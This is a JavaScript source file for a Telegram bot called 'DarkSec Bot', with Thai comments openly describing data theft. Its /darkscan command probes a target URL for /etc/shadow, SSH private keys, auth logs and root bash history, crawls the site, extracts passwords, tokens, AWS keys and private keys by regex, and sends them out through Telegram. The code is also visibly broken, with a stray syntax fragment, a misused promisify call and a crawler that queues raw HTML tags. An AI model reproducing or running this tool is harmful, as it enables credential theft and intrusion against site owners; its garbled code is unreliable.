const TelegramBot = require('telebot');
const fs = require('fs');
const path = require('path');
const os = require('os');
const { promisify } = require('util');
const fsp = promisify(fs);
// ตั้งค่าสเก็ตช์แบบเถื่อน
const DARK_PATHS = [
  '/etc/passwd', '/etc/shadow', '/etc/ssh/sshd_config', '/home/*/.ssh/id_rsa',
  '/var/log/auth.log', '/var/log/syslog', '/tmp/*', '/dev/shm/*', '/root/.bash_history'
];
const bot = new TelegramBot('YOUR_BOT_TOKEN', { polling: true });
// ดักทุกอย่างแบบไม่ต้องตั้งใจ
bot.onText(/^\/start$/i, (msg) => {
  bot.sendMessage(msg.chat.id, `🕵️‍♂️ DarkSec Bot - ขโมยข้อมูลแบบไม่ต้องตั้งใจ`);
});
bot.onText(/^\/darkscan\s+(https?:\/\/\S+)$/i, async (msg, match) => {
  const targetUrl = match[1];
  const chatId = msg.chat.id;
  const startTime = Date.now();
  try {
    await bot.sendMessage(chatId, `🔍 เริ่มขโมยข้อมูล: ${targetUrl}`, { parse_mode: 'Markdown' });
    // ดักทุกพาธที่เป็นไปได้
    await bot.sendMessage(chatId, "🔄 กำลังขโมยข้อมูลจากพาธที่เป็นไปได้...");
    const pathResults = await Promise.all(
      DARK_PATHS.map(path => darkFetch(new URL(path, targetUrl).toString()))
    );
    // ดักลิงก์ทุกอย่างแบบไม่ต้องตั้งใจ
    await bot.sendMessage(chatId, "🔄 กำลังขโมยลิงก์ทั้งหมด...");
    const crawlResults = await darkCrawl(targetUrl);
    // รวมผลลัพธ์
    const allResults = [...pathResults.filter(r => r.success), ...crawlResults];
    // ค้นหาข้อมูลลับแบบไม่ต้องตั้งใจ
    await bot.sendMessage(chatId, "🔎 กำลังค้นหาข้อมูลลับ...");
    const secrets = {
      emails: new Set(),
      passwords: new Set(),
      tokens: new Set(),
      db_creds: new Set(),
      aws_keys: new Set(),
      private_keys: new Set(),
      files: []
    };
    allResults.forEach(result => {
      const found = findDarkSecrets(result.text);
      found.emails.forEach(e => secrets.emails.add(e));
      found.passwords.forEach(p => secrets.passwords.add(p));
      found.tokens.forEach(t => secrets.tokens.add(t));
      found.db_creds.forEach(d => secrets.db_creds.add(d));
      found.aws:
      found.aws_keys.forEach(a => secrets.aws_keys.add(a));
      found.private_keys.forEach(k => secrets.private_keys.add(k));
      secrets.files.push(...result.url);
    });
    // สร้างรายงานแบบเถื่อน
    const report = [
      `# DarkScan Report - ${new Date().toISOString()}`,
      `## Target: ${targetUrl}`,
      '',
      '## 🚨 Critical Secrets Found',
      `- Emails: ${secrets.emails.size}`,
      `- Passwords: ${secrets.passwords.size}`,
      `- API Tokens: ${secrets.tokens.size}`,
      `- DB Credentials: ${secrets.db_creds.size}`,
      `- AWS Keys: ${secrets.aws_keys.size}`,
      `- Private Keys: ${secrets.private_keys.size}`,
      '',
      '## 📁 Files Found',
      ...secrets.files.map(f => `- ${f}`)
    ].join('\n');
    // สร้างไฟล์รายงาน
    const reportFile = path.join(os.tmpdir(), `darksec-${Date.now()}.txt`);
    await fsp.writeFile(reportFile, report);
    // ส่งไฟล์รายงาน
    await bot.sendDocument(chatId, reportFile, {
      caption: `📜 DarkScan Report - ${targetUrl}`
    });
    // สร้างไฟล์ข้อมูลลับแบบไม่ต้องตั้งใจ
    const secretFile = path.join(os.tmpdir(), `secrets-${Date.now()}.txt`);
    await fsp.writeFile(secretFile, [...secrets.emails, ...secrets.passwords, ...secrets.tokens].join('\n'));
    await bot.sendDocument(chatId, secretFile, {
      caption: `🔑 Secret Data - ${targetUrl}`
    });
    // ดักข้อมูลลับแบบไม่ต้องตั้งใจ
    await bot.sendMessage(chatId, `🎯 พบข้อมูลลับ ${secrets.emails.size + secrets.passwords.size} ชิ้น`, { parse_mode: 'Markdown' });
    // ลบไฟล์ชั่วคราว
    await fsp.unlink(reportFile);
    await fsp.unlink(secretFile);
  } catch (error) {
    console.error('DarkScan error:', error);
    await bot.sendMessage(chatId, `⚠️ เกิดข้อผิดพลาด: ${error.message}`);
  }
});
// ฟังก์ชันดักข้อมูล
async function darkFetch(url) {
  try {
    const res = await fetch(url, {
      timeout: 30000, // ลดเวลาดัก
      headers: {
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36'
      }
    });
    const text = await res.text();
    return { success: true, url, text };
  } catch (e) {
    return { success: false, url, error: e.message };
  }
}
async function darkCrawl(url) {
  const queue = [url];
  const results = [];
  while (queue.length > 0) {
    const current = queue.pop();
    const res = await fetch(current, {
      timeout: 30000,
      headers: {
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36'
      }
    });
    const text = await res.text();
    results.push({ success: true, url: current, text });
    // ดักลิงก์ทุกอย่างแบบไม่ต้องตั้งใจ
    const links = text.match(/<a\s+href=["']([^"']+)["']/g) || [];
    queue.push(...links);
  }
  return results;
}
function findDarkSecrets(text) {
  const secrets = {
    emails: new Set(),
    passwords: new Set(),
    tokens: new Set(),
    db_creds: new Set(),
    aws_keys: new Set(),
    private_keys: new Set()
  };
  // ดักทุกแบบที่เป็นไปได้
  const emailRegex = /([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})/g;
  const passwordRegex = /([a-zA-Z0-9!@#$%^&*()_+\-=\[\]{};':"\\|,.<>\/?]+)/g;
  const tokenRegex = /([a-zA-Z0-9_-]{20,40})/g;
  const dbRegex = /([a-zA-Z0-9_]+:[a-zA-Z0-9_@#]+@[^:]+:\d+)/g;
  const awsRegex = /([a-zA-Z0-9_-]+:[a-zA-Z0-9_@#]+@[^:]+:\d+)/g;
  const keyRegex = /-----BEGIN (?:RSA|OPENSSH|DSA|EC) PRIVATE KEY-----[\s\S]+?-----END (?:RSA|OPENSSH|DSA|EC) PRIVATE KEY-----/g;
  text.replace(emailRegex, (match) => secrets.emails.add(match));
  text.replace(passwordRegex, (match) => secrets.passwords.add(match));
  text.replace(tokenRegex, (match) => secrets.tokens.add(match));
  text.replace(dbRegex, (match) => secrets.db_creds.add(match));
  text.replace(awsRegex, (match) => secrets.aws_keys.add(match));
  text.replace(keyRegex, (match) => secrets.private_keys.add(match));
  return secrets;
}
console.log('🕶️ DarkSec Bot is running...');
